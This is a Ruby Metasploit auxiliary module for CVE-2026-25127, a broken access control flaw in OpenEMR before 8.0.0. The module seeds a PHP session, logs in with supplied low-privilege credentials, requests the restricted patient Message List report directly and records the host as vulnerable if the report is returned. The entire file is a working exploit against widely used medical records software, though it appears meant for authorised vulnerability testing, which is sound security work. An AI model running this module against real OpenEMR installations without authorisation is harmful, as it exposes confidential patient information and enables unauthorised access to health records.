class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name'           => 'OpenEMR prior to 8.0.0 Message List Report Broken Access Control',
        'Description'    => %q{
          OpenEMR prior to version 8.0.0 contains a broken access control vulnerability
          in interface/reports/message_list.php. The endpoint lacks a server-side ACL
          check, allowing a low-privilege user without the patients/med ACL permission
          to view the patient Message List report via direct request. This module
          authenticates as a low-privilege user and confirms access to the restricted
          report. Patch ad902d6 (8.0.0) adds the required AclMain::aclCheckCore check.
        },
        'Author'         => [
          'Rezwanul Haque',
          'AMENDER'
        ],
        'License'        => MSF_LICENSE,
        'References'     => [
          ['CVE', '2026-25127']
        ],
        'DisclosureDate' => 'Feb 20, 2026',
        'Notes'          => {
          'Stability'   => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'The low-privilege username', 'lowpriv']),
        OptString.new('PASSWORD', [true, 'The password for the user', '']),
        OptString.new('SITE', [true, 'The OpenEMR site identifier', 'default'])
      ]
    )
  end

  def run
    # Step 1: Seed the PHP session by requesting login screen
    print_status('Seeding PHP session via login screen...')
    res = send_request_cgi(
      'method'   => 'GET',
      'uri'      => normalize_uri(target_uri.path, 'interface', 'login_screen.php'),
      'vars_get' => {
        'site' => datastore['SITE']
      }
    )

    unless res
      print_error('No response from target while seeding session')
      return
    end

    cookies = res.get_cookies
    if cookies.empty?
      print_error('Failed to obtain session cookie')
      return
    end

    print_status("Session cookie obtained")

    # Step 2: Authenticate as low-privilege user
    print_status("Authenticating as #{datastore['USERNAME']}...")
    res = send_request_cgi(
      'method'    => 'POST',
      'uri'       => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'cookie'    => cookies,
      'vars_get'  => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider'                 => 'Default',
        'authUser'                     => datastore['USERNAME'],
        'clearPass'                    => datastore['PASSWORD'],
        'languageChoice'               => '1'
      }
    )

    unless res
      print_error('No response from target during authentication')
      return
    end

    # Check for login failure indicators
    location = res.headers['Location'] || ''
    body = res.body || ''

    if location.include?('login_screen.php') || location.include?('error=1') ||
       body.include?('login_screen.php') || body.include?('error=1')
      print_error('Authentication failed - invalid credentials or login error')
      return
    end

    # Successful login should redirect to main.php with token_main
    unless location.include?('token_main')
      print_error("Authentication may have failed - unexpected response")
      return
    end

    # Refresh cookies after login (session ID may rotate)
    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.empty?

    print_good("Successfully authenticated as #{datastore['USERNAME']}")

    # Step 3: Attempt to access the restricted Message List report
    print_status('Attempting to access Message List report without proper ACL...')
    res = send_request_cgi(
      'method'   => 'GET',
      'uri'      => normalize_uri(target_uri.path, 'interface', 'reports', 'message_list.php'),
      'cookie'   => cookies,
      'vars_get' => {
        'site' => datastore['SITE']
      }
    )

    unless res
      print_error('No response from target when accessing Message List report')
      return
    end

    body = res.body || ''

    # Check for session errors
    if body.include?('Site ID is missing')
      print_error('Site ID missing from session - request failed')
      return
    end

    # Check for access denial markers
    fail_markers = ['not authorized', 'access denied', 'unauthorized', 'login_screen.php']
    denied = fail_markers.any? { |marker| body.downcase.include?(marker.downcase) }

    if denied
      print_error('Access was denied - target may be patched or user lacks session')
      return
    end

    # Check for successful access to Message List report
    if res.code == 200 && body.downcase.include?('message list')
      print_good("CONFIRMED: Low-privilege user '#{datastore['USERNAME']}' accessed Message List report")
      print_good("Response: HTTP #{res.code}, #{body.length} bytes - 'Message List' found in response")
      print_status('Target is vulnerable to CVE-2026-25127 (Broken Access Control)')

      report_vuln(
        host: rhost,
        port: rport,
        proto: 'tcp',
        name: name,
        info: "Low-privilege user '#{datastore['USERNAME']}' accessed restricted Message List report without patients/med ACL",
        refs: references
      )
    else
      print_error("Not confirmed - HTTP #{res.code}, 'Message List' not found in response")
    end
  end
end
